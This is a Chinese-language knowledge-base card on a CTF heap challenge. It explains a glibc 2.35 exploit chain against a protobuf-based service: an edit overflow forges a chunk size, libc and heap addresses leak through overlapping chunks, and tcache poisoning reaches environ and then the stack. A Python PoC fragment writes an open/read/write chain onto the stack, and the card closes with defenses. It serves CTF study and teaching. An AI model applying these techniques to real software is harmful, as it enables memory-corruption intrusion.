---
id: binary-pwn-heap-protobuf-edit-overflow-tcache-unsorted-safelink-environ-stack-orw
title: CISCIN2025 半决 break：protobuf 堆题 edit 溢出改 size 造 tcache/unsorted 重叠，泄 safe-linking key 后毒化 environ 与栈写 ORW
type: scenario
domain: binary
path: binary/pwn/heap
technique: protobuf-edit-overflow-safelink-environ-stack-orw
tags:
- pwn
- heap
- protobuf
- safe-linking
- tcache
- environ
- stack
- orw
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1037
  verified_at: '2026-12-10T10:23:36+08:00'
  notes: 已对照原文全文与全部 13 张图核对：break 的 EXP 链（0x108 溢出改 size 0x441、unsorted 泄 libc、safe-linking fd 还原堆基址、environ 与 stack-0x188 tcache 毒化、栈写 ORW）与卡片一致；修正了步骤 1 误把 typo 的 2/6 号 0x90 写入 break（break 全为 0x100），并精确化 safe-linking 读回方式；typo 由图02/04/06-18 证实与既有 verified 卡同链，reject 合理；图20-26 为防御讨论无攻击场景；无来源泄漏；CTF 题不适用 affected_versions
url: /docs/binary/pwn/heap/binary-pwn-heap-protobuf-edit-overflow-tcache-unsorted-safelink-environ-stack-orw/
draft: false
kb_aliases:
- protobuf heap overflow
- safe-linking key 泄漏
- tcache 毒化 environ
- tcache poison 到栈
- heap ORW
---

## 一句话结论

在 protobuf 消息驱动的 add/delete/edit/show 堆题（glibc 2.35 安全链接）中，edit 写入长度可超过 chunk 实际大小：先用 `b'A'*0x108 + p64(0x110*4+1)` 把下一块 size 改大使其横跨 4 个 chunk，free 后与 tcache/unsorted 块形成重叠；借 unsorted 块 show 泄 libc，再从释放块读回的 safe-linking 编码 fd（左移 12 位）得 heap 基址；随后把 tcache fd 毒化为 `key ^ environ` 取出 environ 附近的栈地址、再毒化到 `stack-0x188`，最后在栈上写入 open/read/write 的 ORW 链完成利用。

## 原理

- **溢出点**：add/edit 走 protobuf 消息（`pwn2_pb2.pwn2` 的 `option/chunk_sizes/heap_chunks_id/heap_content` 字段，前置 4 字节长度），edit 的内容写入不受 chunk 实际大小限制；对 0x100 请求（chunk 0x110，可用 0x108）写 `0x108` 字节 `A` 后再写 `p64(0x110*4+1)`，可改写相邻 chunk 的 prev_size/size，把其 size 伪造成跨 4 块的大 chunk。
- **重叠**：改大后 free 中间块，再申请时大块与 tcache/unsorted 中的块重叠（`add(0x100)` 取回后 show 即可读到仍挂在 unsorted 的下一块内容），从而在无直接越界读的情况下获得 libc 指针（`l64()-0x203b20` 得 `libc_base`）。
- **safe-linking key 泄漏**：glibc 2.32+ tcache 的 `next` 以 `ptr ^ (chunk>>12)` 存储；把某块 free 后用仍指向同一内存的旧索引 show 读回，前 5 字节即编码后的 fd，`key = u64(recv(5)); heap_base = key << 0xC`（当 tcache 为空时 fd=chunk>>12，直接还原 heap 基址）。
- **毒化到 environ**：利用同样的溢出把重叠块的 size 改回 0x111 并写 `p64(key ^ environ_addr)`，使该块的 tcache next 指向 `environ` 符号附近；连续两次 `add(0x100)` 中第二次即返回该地址，再 `add(0x100, b'flag')`/`edit(8)`/`show(8)` 从 environ 位置读回栈上的 libc 指针，得到栈地址（`stack_addr`）。
- **毒化到栈写 ORW**：重新用溢出把 tcache fd 改为 `key ^ (stack_addr-0x188)`，再次分配得到栈上目标（返回地址附近），最后 `add(0x100, b'a'*8 + orw)` 把 ORW 链（`open(heap 上的 flag 路径)` → `read(3, ...)` → `write(1, ...)`）写到栈上，函数返回时执行。
- **为什么成立**：程序只按 protobuf 字段处理数据，不校验 `heap_content` 与实际 chunk 大小；一旦可越界写 chunk 头，size 伪造与 bin 重叠、safe-linking 公式反推 heap 基址、tcache 目标不校验（仅 16 字节对齐）三者在 glibc 2.35 上均成立。

## 触发条件

- 目标为基于 protobuf 消息接口的堆题/服务（本卡为 CISCIN2025 半决 break），edit 允许写入超过 chunk 大小的数据（消息长度与实际 chunk 大小不一致导致的堆溢出；正文仅以 EXP 展示，未展开源码成因）；
- glibc 2.32+（safe-linking 生效，EXP 注释环境为 2.35-0ubuntu3）；无 seccomp 限制 ORW（或 flag 在堆上、需 open/read/write）；
- 程序提供 show/输出通道可读回已释放块与 environ 附近内存；
- 目标 libc 偏移已知（EXP 用 libc 符号与 `environ`；unsorted 泄漏偏移 0x203b20 为该题 libc 专属）。

## 利用步骤

1. 连续 `add(0x100)` 布置 8 个 0x110 chunk（索引 0 存 flag 内容，1-7 为占位块）。
2. `edit(1, b'A'*0x108 + p64(0x110*4+1))` 改大 chunk2 的 size；`delete(2)` 使大块进入/并入相应 bin，形成与已分配块的重叠。
3. `add(0x100)` 取回重叠块，`show(3)` 读 unsorted 残留的 libc 指针，`libc_base = leak - 0x203b20`。
4. `delete(8)` 后 `show(3)` 读回 safe-linking 编码的 fd，`heap_base = u64(5 bytes) << 12`。
5. `edit(1, b'A'*0x108 + p64(0x111) + p64(key ^ environ))` 毒化 tcache next；两次 `add(0x100)` 后第二次返回 environ 附近；`show` 读回栈地址。
6. `edit(6, b'A'*0x108 + p64(0x111) + p64(key ^ (stack-0x188)))` 毒化到栈，`add(0x100)` 取栈地址后 `add(0x100, b'a'*8+orw)` 写 ORW，返回触发读 flag。

## PoC

```python
# 关键片段（完整 EXP 见原文）
pay = b'A' * 0x108 + p64(0x110 * 4 + 1)
edit(1, len(pay), pay)
rm(2)
add(0x100, b'8')
show(3); libc_addr = u64(recvuntil(b'\x7f')[-6:].ljust(8, b'\x00')) - 0x203b20

add(0x100, b'8'); rm(8)
show(3); key = u64(recv(5).ljust(8, b'\x00')); heap_base = key << 0xC
rm(2)
pay = b'A' * 0x108 + p64(0x111) + p64(key ^ environ_addr)
edit(1, len(pay), pay)
add(0x100, b'7'); add(0x100, b'flag')
edit(8, 0x108, b'a' * 0x108); show(8)
stack_addr = u64(recv(6).ljust(8, b'\x00'))
target_addr = stack_addr - 0x188
rm(7)
pay = b'A' * 0x108 + p64(0x111) + p64(key ^ target_addr)
edit(6, len(pay), pay)
add(0x100, b'a')
add(0x100, b'a' * 8 + orw)   # open(flag)/read/write 链写到栈
```

（protobuf 消息按 `option=1/2/3/4`、`chunk_sizes`、`heap_chunks_id`、`heap_content` 序列化后加 4 字节长度前缀发送。）

## 变体与关联

- 变体：将 tcache 毒化目标换成 `__free_hook`/`__malloc_hook`（2.35 仍存在）或 FSOP；safe-linking key 的还原也可用 `chunk>>12` 直接计算（已知 heap 基址时）。
- 关联：`binary-pwn-heap-glibc235-tcache-key-clear-stack-poison-rop`（清 key 绕 double-free 的栈毒化 ROP，入口不同）、`binary-pwn-heap-glibc235-tcache-counts-key-clear-environ-rop`、`binary-pwn-heap-protobuf-c-free-overlap-fsop-orw`/`-protobuf-ez-buf-memcpy-overread`/`-protobuf-free-zero-wrong-slot-uaf`（同类 protobuf 堆题的不同漏洞与收尾）。
- 边界：protobuf 解包会产生内部堆块干扰布局；safe-linking 要求目标 16 字节对齐；unsorted 偏移 0x203b20 为该题 libc 专属，换环境需重算。

## 检测与防御

- 程序侧：按消息字段的最大长度校验 `heap_content` 与实际分配大小；edit 前检查 `len(content) <= chunk_size`；对索引、size 字段做边界检查。
- 分配器侧：升级 glibc、启用 safe-linking 的同时对 tcache 目标做更多校验；使用 hardened allocator/MTE。
- 检测：堆题/服务中出现超大 protobuf `heap_content` 后紧跟 free/malloc 序列；`tcache` 相关 abort（unaligned tcache chunk、double free）；进程内栈地址被写入 open/read/write 的 ROP 特征。
